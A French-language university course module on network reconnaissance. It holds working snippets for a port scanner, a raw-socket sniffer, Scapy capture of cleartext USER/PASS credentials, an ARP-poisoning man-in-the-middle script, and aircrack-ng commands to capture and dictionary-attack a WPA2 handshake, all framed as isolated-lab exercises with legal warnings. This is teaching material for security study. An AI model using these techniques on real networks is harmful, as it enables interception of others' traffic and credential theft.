# Partie 3 — Reconnaissance : explorer le réseau

> **Module :** Introduction à la cybersécurité — Linux et Python
> **Sources :** *Linux Basics for Hackers* (OccupyTheWeb, 2025), chapitres 3 et 14 ; *Black Hat Python*, 2ᵉ édition (Seitz & Arnold, 2021), chapitres 2, 3 et 4
> **Objectif :** la première étape de la kill chain. Comprendre un réseau de l'intérieur, puis construire ses propres outils Python pour le sonder, l'écouter et le cartographier — jusqu'au Wi-Fi.

Cette partie se déroule en **six séances**, sur le réseau isolé du laboratoire. On commence par voir le réseau tel que Linux le décrit, puis on redescend au niveau des **sockets** pour comprendre ce qu'une connexion veut dire, on écrit un sniffer à la main pour voir qu'« il n'y a pas de magie », et on passe enfin à l'outil qui industrialise tout cela, Scapy, avant de terminer sur le sans-fil. Chaque séance se clôt par des exercices « À vous ».

> ⚠️ Tous les outils de cette partie ne visent que le réseau du laboratoire. Sonder, écouter ou cartographier un réseau qu'on n'a pas le droit de toucher est une tentative d'intrusion (Code pénal art. 323-1, 323-7). Écouter le trafic d'autrui expose en plus à l'atteinte au secret des correspondances.

---

## Séance 1 — Le réseau vu de Linux

### Objectifs pédagogiques

À l'issue de cette séance, vous serez capable de :

- lire la configuration réseau d'une machine avec `ip` ;
- lister les connexions et les ports en écoute avec `ss` ;
- expliquer le rôle du DNS et consulter la résolution de noms ;
- dresser la carte du réseau du laboratoire.

### 1. Adresses, réseaux, interfaces

Chaque machine a une ou plusieurs **interfaces** réseau (filaire, Wi-Fi, boucle locale). Chacune porte une **adresse IP** (par exemple `192.168.56.10`) et une **adresse MAC** (l'identifiant matériel de la carte). Le suffixe `/24` d'une adresse indique la taille du réseau local : `192.168.56.0/24` regroupe les adresses de `.1` à `.254`.

```bash
ip addr          # les interfaces et leurs adresses IP
ip link          # l'état des interfaces (et les adresses MAC)
ip route         # par où sortent les paquets (la passerelle)
ip neigh         # la table ARP : les voisins connus (IP ↔ MAC)
```

Sous Ubuntu, `ip` remplace l'ancienne commande `ifconfig` des livres. La table ARP (`ip neigh`) nous resservira : c'est elle qu'une attaque d'empoisonnement ARP vient corrompre (séance 5).

### 2. Qui écoute ? La commande ss

Un **port** ouvert est un service qui attend des connexions (revoir `systemctl` en partie 1). Pour lister les ports en écoute **sur sa propre machine** :

```bash
ss -tlnp         # TCP (-t), en écoute (-l), sans résoudre les noms (-n), + programme (-p)
ss -tan          # toutes les connexions TCP, établies ou non
```

`ss` remplace l'ancien `netstat`. C'est la vue « de l'intérieur » ; le scanner de ports donnera la vue « de l'extérieur ».

### 3. Le DNS : des noms vers des adresses

On tape des noms (`serveur-rendu.studio`), mais le réseau travaille avec des adresses IP. Le **DNS** fait la traduction. Deux fichiers et deux outils :

```bash
cat /etc/hosts           # correspondances locales, lues en priorité
cat /etc/resolv.conf     # le serveur DNS interrogé pour le reste
host serveur.labo        # résoudre un nom (paquet bind9-dnsutils)
dig serveur.labo         # la version détaillée
```

Pour un attaquant, le DNS est une mine : les noms de machines (`sauvegarde`, `vpn`, `rendu`) trahissent le rôle de chaque serveur.

### 4. Dresser la carte

En croisant `ip route` (le réseau local et la passerelle), `ip neigh` (les voisins déjà vus) et le scanner de ports de la partie 1, on obtient une première carte : quelles machines, quels services. C'est le point de départ de toute la suite.

> ⚠️ Le scan actif de machines du laboratoire est autorisé ; il l'est **uniquement** là. Un balayage de réseau laisse des traces et déclenche les alarmes d'un défenseur — ce qu'on apprendra justement à détecter.

### Exercices

> **À vous 1.** Donnez l'adresse IP et l'adresse MAC de votre VM, ainsi que l'adresse de sa passerelle. Quelle est la taille (`/xx`) du réseau du laboratoire ?

> **À vous 2.** Listez les ports en écoute sur votre VM. Pour chacun, dites quel service vous imaginez. Démarrez le serveur SSH (partie 1) et vérifiez qu'un port apparaît.

> **À vous 3.** Ajoutez une correspondance dans `/etc/hosts` pour qu'un nom de votre choix pointe vers une cible du laboratoire, puis vérifiez avec `host`.

---

## Séance 2 — Les sockets en Python

### Objectifs pédagogiques

À l'issue de cette séance, vous serez capable de :

- expliquer ce qu'est une socket ;
- écrire un client TCP et un client UDP ;
- écrire un petit serveur TCP ;
- réécrire le scanner de ports en Python.

### 1. Qu'est-ce qu'une socket ?

Une **socket** est le point de contact d'un programme avec le réseau : une prise par laquelle il envoie et reçoit des octets. Une connexion TCP, c'est deux sockets reliées, une de chaque côté. C'est l'objet que toutes les bibliothèques réseau construisent par-dessus ; on commence donc par lui.

### 2. Un client TCP

```python
import socket

cible = "192.168.56.10"
port = 80

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)   # IPv4, TCP
s.connect((cible, port))
s.sendall(b"GET / HTTP/1.1\r\nHost: cible\r\n\r\n")      # b"" : des octets, pas du texte
reponse = s.recv(4096)
print(reponse.decode(errors="ignore"))
s.close()
```

`AF_INET` désigne IPv4, `SOCK_STREAM` désigne TCP. On envoie des **octets** (`b"..."`), pas du texte : le réseau ne connaît que les octets.

### 3. Un client UDP, un serveur TCP

UDP n'établit pas de connexion : on envoie, sans garantie de réception.

```python
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)    # UDP
s.sendto(b"salut", ("192.168.56.10", 9999))
```

Côté serveur, on **écoute** et on accepte les connexions entrantes :

```python
serveur = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
serveur.bind(("0.0.0.0", 9999))      # sur toutes les interfaces, port 9999
serveur.listen()
print("En attente...")
client, adresse = serveur.accept()   # bloque jusqu'à une connexion
print("Connexion de", adresse)
client.sendall(b"Bonjour du serveur\n")
client.close()
```

On vient de reconstruire, en quelques lignes, ce que fait l'outil `netcat` installé en partie 1 : un bout parle, l'autre écoute.

### 4. Le scanner de ports, version Python

On reprend le scanner Bash de la partie 1, en plus solide :

```python
import socket

def port_ouvert(cible, port):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(1)                  # ne pas attendre indéfiniment
    try:
        s.connect((cible, port))
        return True
    except (socket.timeout, ConnectionRefusedError, OSError):
        return False
    finally:
        s.close()

cible = "192.168.56.10"
for port in [22, 80, 443, 3306, 8080]:
    if port_ouvert(cible, port):
        print(f"port {port} : OUVERT")
```

C'est le principe de `nmap`, l'outil de référence installé en partie 1. `nmap` fait bien plus (il identifie le service et sa version, il est rapide et discret), mais on sait désormais ce qu'il fait au fond : tenter une connexion et noter qui répond.

### Exercices

> **À vous 1.** Lancez le serveur TCP, puis connectez-vous dessus avec votre client — ou avec `nc 192.168.56.10 9999`. Faites afficher au serveur ce que le client envoie.

> **À vous 2.** Transformez le scanner pour qu'il balaie une **plage** de ports (par exemple 1 à 100) avec `range`, et qu'il affiche à la fin le nombre de ports ouverts.

> **À vous 3.** Comparez votre scanner à `nmap 192.168.56.10` sur une cible du laboratoire. Trouvez-vous les mêmes ports ? Qu'apporte `nmap` en plus (indice : `nmap -sV`) ?

---

## Séance 3 — Relais TCP et SSH

### Objectifs pédagogiques

À l'issue de cette séance, vous serez capable de :

- expliquer l'intérêt d'un relais (proxy) pour observer un trafic ;
- piloter une machine à distance en SSH depuis Python avec `paramiko`.

### 1. Un relais TCP pour observer

Un **relais** se place entre un client et un serveur : il transmet les octets dans les deux sens, et peut les **afficher** au passage. C'est l'outil de base pour comprendre un protocole qu'on ne connaît pas.

```python
import socket, threading

def relai(source, destination):
    while True:
        donnees = source.recv(4096)
        if not donnees:
            break
        print(donnees[:80])          # on observe au passage
        destination.sendall(donnees)

# écoute locale, puis connexion vers la vraie cible, et on relie les deux sens
# (schéma simplifié ; voir Black Hat Python ch. 2 pour la version complète)
```

La même idée, placée entre une victime et sa passerelle, devient une attaque de l'homme du milieu — ce qu'on réalisera avec Scapy en séance 5.

### 2. SSH depuis Python : paramiko

`paramiko` est une bibliothèque qui parle le protocole SSH. On l'installe dans l'environnement virtuel :

```bash
source ~/venv-cyber/bin/activate
pip install paramiko
```

```python
import paramiko

client = paramiko.SSHClient()
client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
client.connect("192.168.56.10", username="etudiant", password="motdepasse")

_, sortie, _ = client.exec_command("whoami && hostname")
print(sortie.read().decode())
client.close()
```

En quelques lignes, on exécute une commande sur une machine distante et on en lit le résultat. C'est l'ossature d'un outil d'administration… ou de contrôle à distance, selon l'intention — on retrouvera cette bascule dans la partie Post-exploitation.

### 3. Les tunnels SSH (notion)

SSH sait aussi **transporter** une autre connexion dans son canal chiffré : c'est le *tunnel*. Il permet d'atteindre un service qui n'est pas directement accessible, en passant par une machine qui l'est. On le mentionne ici ; on l'emploiera au besoin plus tard.

### Exercices

> **À vous 1.** Depuis Python et `paramiko`, connectez-vous à une cible du laboratoire et affichez le résultat de `uname -a` et `ip addr`.

> **À vous 2.** Expliquez, en trois phrases, pourquoi un relais qui affiche le trafic est inoffensif sur un protocole en clair mais inutile sur un protocole chiffré comme HTTPS.

---

## Séance 4 — Écrire un sniffer à la main

### Objectifs pédagogiques

À l'issue de cette séance, vous serez capable de :

- expliquer ce qu'est la capture de paquets et pourquoi elle exige les droits root ;
- capturer des paquets bruts en Python ;
- décoder un en-tête IP avec le module `struct`.

> ⚠️ C'est la séance la plus technique de la partie. L'objectif n'est pas de tout retenir, mais de **voir ce qu'il y a sous le capot** avant d'utiliser Scapy, qui le cache. « Rien n'est magique. »

### 1. Capturer, c'est écouter la carte réseau

Un **sniffer** demande à la carte réseau de lui livrer les paquets bruts, en-têtes compris. Cela exige les droits **root** (on lance avec `sudo`) et, pour voir le trafic des autres, un réseau qui le laisse passer. Les outils `tcpdump` et `wireshark` (partie 1) font cela ; on va en écrire une version minimale.

### 2. Une socket brute

```python
import socket

# capture les paquets ICMP (ceux de la commande ping)
sniffer = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
sniffer.bind(("0.0.0.0", 0))
sniffer.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)  # inclure l'en-tête IP

print("À l'écoute… (lancez un ping vers cette machine)")
paquet = sniffer.recvfrom(65565)[0]      # on reçoit un paquet brut
print(len(paquet), "octets reçus")
```

Comme on lit une socket brute, on lance le script avec les droits root. Attention : `sudo` n'utilise pas l'environnement virtuel ; on appelle donc l'interpréteur de l'environnement explicitement :

```bash
sudo ~/venv-cyber/bin/python sniffer.py
```

### 3. Décoder l'en-tête IP avec struct

Un paquet n'est qu'une suite d'octets. Le module `struct` découpe cette suite selon le format d'un en-tête IP (ses vingt premiers octets) :

```python
import struct, socket

entete = paquet[0:20]
champs = struct.unpack("!BBHHHBBH4s4s", entete)   # ! = ordre réseau
source = socket.inet_ntoa(champs[8])              # 4 octets → "a.b.c.d"
destination = socket.inet_ntoa(champs[9])
print(f"{source} -> {destination}")
```

Chaque lettre du format décrit un morceau de l'en-tête (`B` un octet, `H` deux octets, `4s` quatre octets d'adresse). On vient de lire, à la main, **qui parle à qui** sur le réseau. C'est exactement ce que Wireshark affiche — en plus joli.

### Exercices

> **À vous 1.** Lancez le sniffer, puis depuis une autre machine du laboratoire faites `ping` vers votre VM. Affichez, pour chaque paquet reçu, la source et la destination.

> **À vous 2.** En vous aidant du manuel, ajoutez l'affichage du champ **TTL** de l'en-tête IP (il indique combien de routeurs le paquet peut encore traverser).

> **À vous 3.** Pourquoi faut-il `sudo` ? Que se passe-t-il si on lance le script sans ?

---

## Séance 5 — Scapy : écouter, détourner, rejouer

### Objectifs pédagogiques

À l'issue de cette séance, vous serez capable de :

- capturer et filtrer du trafic avec Scapy ;
- expliquer et réaliser un empoisonnement ARP dans le laboratoire ;
- relire une capture (fichier pcap) pour y chercher des informations.

### 1. Scapy, le couteau suisse des paquets

`scapy` fabrique, envoie, capture et décode des paquets en quelques mots — ce qui nous a demandé une socket brute et `struct` tient maintenant en une ligne. Installation, puis exécution avec les droits root :

```bash
pip install scapy                       # dans l'environnement virtuel
sudo ~/venv-cyber/bin/python ecoute.py
```

```python
from scapy.all import sniff

def montrer(paquet):
    print(paquet.summary())

sniff(count=10, prn=montrer)             # capture 10 paquets et les résume
```

### 2. Lire les identifiants qui passent en clair

Certains vieux protocoles font transiter les identifiants **en clair**. Sur le réseau du laboratoire, on peut le constater en filtrant la capture :

```python
from scapy.all import sniff

def chercher(paquet):
    if paquet.haslayer("Raw"):
        contenu = bytes(paquet["Raw"].load)
        if b"USER" in contenu or b"PASS" in contenu:
            print(contenu)

sniff(filter="tcp", prn=chercher, store=0)
```

La leçon est pour le défenseur : **tout ce qui n'est pas chiffré est lisible**. C'est l'argument massue en faveur de HTTPS, SSH et des protocoles chiffrés.

### 3. L'empoisonnement ARP

Pour écouter le trafic d'une autre machine sur un réseau commuté, l'attaquant ment : il envoie de fausses réponses ARP pour faire croire à la victime que **son** adresse MAC est celle de la passerelle. Le trafic de la victime passe alors par lui. C'est l'attaque de l'homme du milieu la plus classique.

```python
from scapy.all import ARP, send

victime = "192.168.56.20"
passerelle = "192.168.56.1"

# on dit à la victime : « la passerelle, c'est MOI »
faux = ARP(op=2, pdst=victime, psrc=passerelle)
send(faux, loop=1, inter=2)              # à répéter pour maintenir le mensonge
```

> ⚠️ Cette attaque **coupe ou détourne** le trafic d'une machine : strictement réservée au laboratoire isolé, sur une VM victime prévue à cet effet. La relancer sur un vrai réseau est une entrave à un STAD (art. 323-2). On apprendra à la **détecter** dans la partie Défense : une passerelle dont l'adresse MAC change est un signal d'alarme (revoir `ip neigh`).

### 4. Relire une capture : les fichiers pcap

`tcpdump` et Wireshark enregistrent le trafic dans un fichier **pcap** qu'on relit à froid :

```python
from scapy.all import rdpcap

paquets = rdpcap("capture.pcap")
print(len(paquets), "paquets")
for p in paquets[:5]:
    print(p.summary())
```

Relire une capture faite pendant un incident est le pain quotidien de l'analyse défensive.

### Exercices

> **À vous 1.** Capturez dix paquets avec Scapy pendant que vous naviguez vers une cible du laboratoire. Résumez-les et identifiez les protocoles.

> **À vous 2 — en binôme, en labo.** L'un lance l'empoisonnement ARP vers la VM de l'autre, l'autre observe sa table `ip neigh` avant et après. Qu'y voit-on changer ? Arrêtez l'attaque et vérifiez le retour à la normale.

> **À vous 3.** Relisez un fichier pcap fourni par l'enseignant et comptez combien de paquets concernent chaque protocole.

---

## Séance 6 — Le sans-fil : Wi-Fi et Bluetooth

### Objectifs pédagogiques

À l'issue de cette séance, vous serez capable de :

- expliquer comment on écoute un réseau Wi-Fi ;
- repérer les réseaux et les clients autour de soi avec la suite aircrack-ng ;
- décrire comment une poignée de main WPA2 se capture, puis se teste hors ligne.

> ⚠️ Cette séance utilise **exclusivement** le point d'accès Wi-Fi dédié du laboratoire. Capturer ou tester un autre réseau sans fil, même « pour voir », est illégal (interception de correspondances, accès frauduleux). Le cadre est ici encore plus strict que pour le réseau filaire.

### 1. Écouter l'air : le mode moniteur

Une carte Wi-Fi ordinaire ne lit que ce qui lui est adressé. Le **mode moniteur** la fait écouter tout l'air ambiant. Il faut une carte compatible.

```bash
sudo airmon-ng start wlan0        # passe la carte en mode moniteur (devient wlan0mon)
```

<!--
TODO (enseignant) : prévoir une carte/clé Wi-Fi compatible mode moniteur par
poste (le mode moniteur ne marche pas avec toutes les puces). Vérifier le nom
de l'interface (wlan0) sur les machines de la salle, et confirmer que le point
d'accès dédié est bien en WPA2 pour l'exercice de capture de poignée de main.
-->

### 2. Repérer les réseaux et les clients

```bash
sudo airodump-ng wlan0mon         # liste les réseaux (BSSID, canal, chiffrement)
                                  # et les clients connectés
```

C'est la reconnaissance sans fil : qui émet, sur quel canal, avec quel chiffrement, et qui est connecté. On repère ainsi le point d'accès du laboratoire et son canal.

### 3. Capturer la poignée de main, puis la tester

Quand un client se connecte à un réseau WPA2, il échange une **poignée de main** (*handshake*) qui dépend du mot de passe. En la capturant, on peut ensuite tester des mots de passe **hors ligne** :

```bash
# on se concentre sur un réseau précis et on enregistre
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w capture wlan0mon

# une fois une poignée de main capturée, on la teste contre une liste de mots
aircrack-ng -w wordlist.txt capture-01.cap
```

On retrouve **exactement** la logique du casseur de mots de passe de la partie 2 : on ne « déchiffre » rien, on essaie des mots d'une liste et on compare. D'où la même conclusion défensive : un mot de passe Wi-Fi long et non deviné est la seule vraie protection.

### 4. Bluetooth (survol)

Le Bluetooth se découvre de façon analogue, avec d'autres outils :

```bash
bluetoothctl           # puis « scan on » pour lister les appareils visibles
```

Beaucoup d'appareils restent détectables en permanence : c'est déjà une information pour un attaquant (présence, type de matériel).

### Exercices

> **À vous 1.** Passez votre carte en mode moniteur et listez les réseaux visibles depuis le laboratoire. Donnez le BSSID, le canal et le type de chiffrement du point d'accès dédié.

> **À vous 2 — TP encadré.** Sous la conduite de l'enseignant, capturez une poignée de main WPA2 sur le réseau dédié, puis testez-la contre une petite liste de mots contenant le bon. Rapprochez la démarche de celle de la partie 2.

> **À vous 3.** Listez les appareils Bluetooth visibles autour de vous. En quoi la simple visibilité est-elle déjà une fuite d'information ?
